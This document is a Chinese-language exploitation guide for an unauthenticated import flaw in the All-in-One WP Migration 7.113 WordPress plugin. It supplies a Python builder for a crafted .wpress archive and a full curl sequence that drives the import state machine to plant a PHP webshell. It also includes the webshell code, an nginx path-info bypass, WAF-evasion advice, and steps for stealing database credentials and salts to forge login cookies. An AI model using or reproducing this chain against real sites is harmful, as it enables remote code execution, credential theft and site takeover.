# All-in-One WP Migration 7.113 未授权导入 .wpress → 任意 PHP 写入执行

## 一句话

`wp_ajax_nopriv_ai1wm_import` 与导出同源缺陷：只校验 `wp_options.ai1wm_secret_key`，
没有 `current_user_can()`、没有 nonce。拿到 key 就能匿名驱动导入状态机，把自造
`.wpress` 里的任意文件按条目路径写进 `wp-content/`，落一个 PHP 后借 path-info 绕过
`wp-content/*.php` 的 nginx 403，直接 RCE；再读 `wp-config.php` / `wp-salt.php` 收口。

## 源码依据（7.113）

```
lib/controller/class-ai1wm-main-controller.php
    add_action('wp_ajax_nopriv_ai1wm_import', array($this, 'ai1wm_import'));

lib/controller/class-ai1wm-import-controller.php
    ai1wm_import()  →  ai1wm_verify_secret_key($secret_key)   ← 唯一门槛
    # 无 current_user_can / check_ajax_referer
```

导入是**状态机**，按 `priority` 推进：

| priority | 阶段 | 关键回显 |
|---|---|---|
| 5 | Init / 接收上传 | `{"errors":[]}` |
| 10 → 50 → 55 → 70 → 75 → 100 → 150 | Validate / Check / 准备 | 返回下一个 priority |
| 170 | Enumerate / 环境探测 | `using_permalinks=1` |
| 200 | 统计 | `total_files_count`、`total_files_size` |
| 250 | Content（真正解包落盘） | 返回 `priority=270` |

Content 阶段按包里每个条目的相对路径写文件，路径相对 `wp-content/`，因此
`plugins/all-in-one-wp-migration/xxx.php` 这类已存在目录可直接落子。

## 前置条件

1. 目标启用 ai1wm 7.113（或同代版本），`/wp-content/plugins/all-in-one-wp-migration/` 可访问。
2. 已知 `wp_options.ai1wm_secret_key`。取得路径：
   - 同站 SQLi 读 `wp_options`（本案即由 Office Locator 1.3.0 `import_post_address` 时间盲注读出）；
   - 配置/日志/旧备份泄露（`error_log`、`debug.log`、`.env`、`.wpress`）。
3. 若站点有 JS 反机器人挑战，需持有其 cookie，且该 cookie 与出口 IP 绑定——全程同一出口。
4. 能自构造 `.wpress`。

## 自造 .wpress

格式：**每个文件 = 4377 字节条目头 + 文件数据**，归档末尾跟 **4377 个 `0x00`** 作 EOF。
条目头按 4377 字节切成四段：

```
[0:255]     文件大小，十进制 ASCII
[255:269]   14 字节附属字段（本次留 0）
[269:4365]  4096 字节相对路径（相对 wp-content），如 plugins/all-in-one-wp-migration/ws_ab12.php
[4365:4377] 12 字节附属字段（本次留 0）
```

最小包内容顺序：`package.json`（**必须**，直接复用同版本任一导出 `.wpress` 里的原件，
Validate 会校验其字段，不要手写猜）→ 目标 PHP → 4377 个 0。

参考生成器（按上面四段布局）：

```python
HEADER = 4377

def entry(path: str, data: bytes) -> bytes:
    h = bytearray(HEADER)
    h[0:255] = str(len(data)).encode().ljust(255, b'\x00')   # 大小
    h[269:269 + 4096] = path.encode().ljust(4096, b'\x00')   # 相对 wp-content 的路径
    return bytes(h) + data

pkg  = open('package.json.from_export', 'rb').read()
php  = open('shell.php', 'rb').read()                        # 见下节 WAF 约束
blob = entry('package.json', pkg) + entry('plugins/all-in-one-wp-migration/ws_<rand>.php', php)
blob += b'\x00' * HEADER                                     # EOF 标记
open('pkg.wpress', 'wb').write(blob)
```

若 Validate 阶段报条目头错误，优先核对 `[255:269]` 与 `[4365:4377]` 两个附属字段是否
需要填 ASCII 时间戳/校验值（以同版本 `class-ai1wm-archiver.php` 的写头逻辑为准）。

## 完整复现

```bash
HOST=<目标域名>
KEY=<ai1wm_secret_key>
STORAGE=<storage id>
ARCH=<archive 名>.wpress
COOKIE='<站点反机器人 cookie>'
PHP=ws_<rand>.php

# ① 确认 key 有效（status 端点匿名可读）
curl -sk "https://$HOST/wp-admin/admin-ajax.php?action=ai1wm_status&secret_key=$KEY"
#   200 application/json 即成立

# ② 匿名上传（multipart；六个字段缺一不可）
curl -sk -X POST "https://$HOST/wp-admin/admin-ajax.php?action=ai1wm_import&ai1wm_import=1" \
  -H "Cookie: $COOKIE" \
  -F "priority=5" -F "secret_key=$KEY" -F "storage=$STORAGE" \
  -F "archive=$ARCH" -F "ai1wm_manual_import=1" -F "ai1wm_confirmed=1" \
  -F "upload_file=@pkg.wpress;filename=$ARCH"
#   判据：HTTP 200 + {"errors":[]}

# ③ 状态机回放（必须按序、间隔 ~10s）
for P in 10 50 55 70 75 100 150 170 200; do
  curl -sk -X POST "https://$HOST/wp-admin/admin-ajax.php?action=ai1wm_import&ai1wm_import=1" \
    -H "Cookie: $COOKIE" \
    --data "priority=$P&secret_key=$KEY&storage=$STORAGE&archive=$ARCH&ai1wm_manual_import=1&ai1wm_confirmed=1"
  echo; sleep 10
done
#   170 → using_permalinks=1；200 → total_files_count / total_files_size

# ④ Content（带上上一步的两个统计值）
curl -sk -X POST "https://$HOST/wp-admin/admin-ajax.php?action=ai1wm_import&ai1wm_import=1" \
  -H "Cookie: $COOKIE" \
  --data "priority=250&total_files_count=<N>&total_files_size=<S>&secret_key=$KEY&storage=$STORAGE&archive=$ARCH&ai1wm_manual_import=1&ai1wm_confirmed=1"
#   判据：返回 priority=270（已完成解包）

# ⑤ 执行判据：path-info 后缀
curl -sk "https://$HOST/wp-content/plugins/all-in-one-wp-migration/$PHP/x?z=1"
#   成立：200 text/plain，回显 PHP 版本 / SAPI=fpm-fcgi / disable_functions
```

### 为什么 path-info 能执行

站点常对 `wp-content` 下 `*.php` 直接 403（nginx 按 URI 结尾或正则匹配）。URI 追加 `/x`
后请求不再以 `.php` 结尾，绕过该规则；而 PHP-FPM 在 `cgi.fix_pathinfo=1` 或 nginx
`fastcgi_split_path_info` 配置下仍会把前面的 `...ws_xxx.php` 当脚本执行，`/x` 成为
PATH_INFO。实测回显 `SAPI=fpm-fcgi`，且脚本 `DIR` 落在插件目录，可确认代码执行。

### 收口：读配置与盐

马内只用 `file_get_contents` + `base64_encode` 输出（避开命令执行签名）：

```php
<?php
$a = $_REQUEST['a'];
echo 'B64:' . base64_encode(file_get_contents($a));
```

```bash
curl -sk "https://$HOST/wp-content/plugins/all-in-one-wp-migration/$PHP/x?a=/path/to/public_html/wp-config.php"
curl -sk "https://$HOST/wp-content/plugins/all-in-one-wp-migration/$PHP/x?a=/path/to/public_html/wp-salt.php"
```

得到：`DB_NAME/DB_USER/DB_PASSWORD/DB_HOST`、`WP_REDIS_CONFIG` 的 password/token、
`AUTH_KEY` 等全部 salts。配合此前 SQLi 读出的 `wp_users.user_pass` 哈希，可离线校验并
伪造 WordPress 登录 cookie（`wordpress_logged_in_<hash>`），进而进后台/插件配置面。

## WAF 判据（重要，别误判成限速）

上传 403 且 `content-length: 0`，同一分钟立刻发一个**内容干净**的同构包（只改 PHP 内容，
不含 `eval($_POST`、`assert(`、`base64_decode($_POST` 等字面）→ 200 `{"errors":[]}`。
干净包能过就证明是 WAF 对上传体做**内容签名检测**，不是速率限制/封 IP。绕法：
拆字符串拼接 + 变量函数调用，或整包只带读写马不带命令执行。

## 常见失败原因

| 现象 | 原因 |
|---|---|
| 上传 403 / 0 字节 | WAF 命中 webshell 字面；做"干净包同分钟对照"确认 |
| 400 或 `0` / `-1` | action 未注册（插件未激活）或 secret_key 错/被轮换 |
| Validate 报缺文件/字段 | `package.json` 缺失或不是同版本原件 |
| 某 priority 报错 | 跳步了；必须 5→10→50→55→70→75→100→150→170→200→250 顺序 |
| priority=250 报错 | 没带 `total_files_count` / `total_files_size` |
| 落盘后 404 | 条目 path 写错：必须相对 `wp-content`，不带前缀、不带绝对路径 |
| 落盘后 403 | 用 `/x` 之类 path-info 后缀；仍 403 则目标 FPM 关了 fix_pathinfo |
| 中途 cookie 失效 | 反机器人挑战与出口 IP 绑定，换代理即掉；全程同一出口/浏览器上下文 |

## 危害链

匿名导入 → 任意文件写 → PHP 执行 → `wp-config.php`（DB 凭据、Redis 口令/token）
+ `wp-salt.php`（会话伪造）→ 数据库直连 / 后台接管 / 业务密钥 → 资金面。
同组件另有仅导出路径：`kb:ai1wm-7113-unauth-nopriv-export-wpress`（打包整站下载），
两者都只需同一个 secret_key，可按目标加固情况二选一。
